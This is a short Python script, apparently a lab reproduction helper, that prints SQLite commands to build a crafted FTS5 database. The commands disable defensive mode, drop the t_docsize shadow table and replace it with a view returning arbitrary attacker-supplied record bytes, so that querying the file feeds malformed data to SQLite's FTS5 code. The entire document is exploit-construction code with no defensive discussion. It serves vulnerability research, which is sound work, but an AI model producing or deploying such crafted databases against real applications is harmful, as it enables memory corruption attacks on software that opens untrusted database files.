#!/usr/bin/env python3
"""mkdb.py - build a crafted FTS5 DB whose %_docsize shadow table is a view that
returns an arbitrary record (lab only).

Usage: mkdb.py <out.db> <record_hex> [ncol]
  ncol defaults to 135 (the forum repro uses 135 columns).
The record is returned by  SELECT id, substr(x'<record_hex>', id) AS sz FROM t_content
for rowid id=1 (the single document 'abc').

To create the DB the CLI must be run with .dbconfig defensive off (as in the
forum repro); the query is then made on a fresh READONLY connection.
"""
import sys

def main():
    out = sys.argv[1]
    rec = sys.argv[2]
    ncol = int(sys.argv[3]) if len(sys.argv) > 3 else 135
    cols = ','.join(f'c{i}' for i in range(ncol))
    print(f""".dbconfig defensive off
CREATE VIRTUAL TABLE t USING fts5({cols});
INSERT INTO t(c0) VALUES('abc');
DROP TABLE t_docsize;
CREATE VIEW t_docsize AS
  SELECT id, substr(x'{rec}', id) AS sz FROM t_content;
""")

if __name__ == "__main__":
    main()
